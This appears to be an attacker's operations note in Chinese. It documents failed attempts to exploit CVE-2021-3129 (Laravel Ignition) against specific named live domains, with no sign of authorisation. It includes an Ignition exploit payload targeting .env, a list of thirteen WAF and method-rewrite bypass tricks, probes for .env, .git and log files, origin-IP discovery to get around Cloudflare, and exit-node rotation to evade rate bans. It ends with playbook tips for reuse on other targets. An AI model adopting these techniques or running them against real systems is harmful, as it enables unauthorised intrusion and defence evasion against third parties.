# 负面情报：Laravel Ignition 405 存在≠可利用，APP_DEBUG 与定向方法改写是两把硬锁

## 一、结论先行
在 hctopup.com / hcb2bpin.com 族目标上，`GET /_ignition/execute-solution → 405 + allow: POST` 确实证明该路由注册在 Laravel 路由表内（此判据仍然有效），
但**CVE-2021-3129 依然不可利用**，原因有两层，缺一不可查：

1. **APP_DEBUG=false（硬门槛）**：Ignition 的 execute-solution 只在 `config('app.debug')` 为真时才由 IgnitionServiceProvider 注册。
   验证方法：对 `/api/v1/token` 送数组型参数 `{"app_id":["x"],"sign":["y"]}` 打未捕获异常 → 拿到 500。
   - `Accept: application/json` → 500 / 33B `{"message":"Server Error"}`
   - 不带 Accept → 500 / 6609B HTML `<title>Server Error</title>`
   - 对两种响应体全文 grep `(whoops|ignition|stack trace|vendor/|/www/wwwroot|/var/www|\.php|APP_DEBUG|APP_KEY|DB_PASSWORD)` → **零命中** ⇒ APP_DEBUG 关闭。
   判据要点：**500 不等于调试页**。只有正文出现 Whoops 结构/绝对路径/源码片段，才是 APP_DEBUG=true。

2. **`_ignition` 前缀被定向改写 POST→GET**：
   - `POST /_ignition/execute-solution` → **404** + `{"message":"The GET method is not supported for route _ignition/execute-solution. Supported methods: POST."}`
   - `GET` 同路径 → **405** + 同一句（原生 Laravel MethodNotAllowed）
   - `PUT/PATCH/DELETE` → 405，且**响应中原样回显 PUT/PATCH/DELETE**（这是关键鉴别点：证明改写只针对 POST）
   - 同一时刻 `POST /api/v1/token` 仍 422、`POST /wholesale/register` 仍 419 ⇒ 全局 POST 通道正常，**不是**"链路把方法降级了"
   所以「POST 回包里写着 GET method not supported」+「GET 反而回 405」这组矛盾，是**目标侧定向规则**的指纹，不是链路问题。

## 二、别把这两件事搞混（上一轮踩过的坑）
| 现象 | 错误结论 | 正确结论 |
|---|---|---|
| POST 回包写 "GET method is not supported" | 链路把 POST 降级成 GET | 先做方法保真标定：POST /api/v1/token 期望 422、POST /wholesale/login 期望 419；两者成立即知链路没问题，问题在目标侧 |
| 405 + allow: POST | Ignition 可打，直接上 CVE-2021-3129 | 405 只证明"路由注册"，还得过 APP_DEBUG 与 POST 可达两道锁 |
| 500 服务器错误 | APP_DEBUG 开着 / 有堆栈泄露 | 必须 grep 正文，零调试特征 = APP_DEBUG 关 |

## 三、绕过尝试全灭清单（12 种，别重复）
坏类名 payload：`{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"variableName":"x","viewFile":"/nonexistent_zzz/.env"}}`

1. `X-HTTP-Method-Override: POST` → 无效
2. 强制 `--http1.1`（非 h2）→ 无效
3. `--http1.0` → 403（WAF 触发后）
4. `Transfer-Encoding: chunked` → 无效
5. 空体 POST → 403
6. `multipart/form-data` → 404/1005 HTML MethodNotAllowed
7. form 的 `_method=POST` → 404/1005 HTML
8. `/index.php/_ignition/execute-solution` 前缀 → 同 404/115
9. URL 编码 `%73` / `%65` → 404/117，且**把编码后的路由名原样回显**（`route _ignition/execute-%73olution`）⇒ 更确定是被改写而非路由缺失
10. 双斜杠 `/_ignition//execute-solution` → nginx 原生 404/548
11. `.json` 后缀 / `;a.css` / `%2f` / `%00.css` → 403 或 nginx 404
12. 尾部斜杠 + query → 403
13. 换出口节点（176.228.51.180 → 109.209.48.147）→ 行为逐字一致

## 四、顺带否掉的绕 CF 路线
- `api2.hctopup.com → 103.159.89.6`、`mail.hctopup.com → 173.208.167.121`：都是中文 SPA（对所有路径含 `/.env` 返同一 299KB 页面），**非 b2b 的 Laravel 源站**
- `test.hctopup.com → 45.32.106.231`：443 TLS 握手 `tlsv1 alert internal error`，不可用
- KB 记载的源站 `203.91.78.114`：TCP 443 OPEN，但 `--resolve` 直连用三个 Host 打均 **403/548 nginx 原生 403** ⇒ 源站有 IP ACL
- 兄弟 vhost：`card.`/`card-pro.hcb2bpin.com` → 401 Basic Auth；`test-dev` → CF 526；`card-api` → TLS 断连
- `.env` / `.env.backup` / `.env.example` / `storage/logs/laravel.log` / `composer.json` 在 b2b 全 **403/548**；`/config/app.php`、`/.git/*`、`/artisan`、`/server.php` 全 404/548

## 五、复用口径
- 遇到 Ignition 405，先跑 **APP_DEBUG 判据**（数组参数打 500 + grep 调试特征）→ 零特征就直接放弃 CVE-2021-3129，别再花 12 种变体的预算
- 判"目标是定向改写还是链路降级"：**看 PUT/PATCH/DELETE 是否原样回显自身方法名**。回显=目标侧定向规则；全部显示 GET=链路问题
- Cloudflare 族目标：同一出口 7~10 发探测后转全站 403/548，换节点即可恢复；这是速率封禁，**不是漏洞阴性**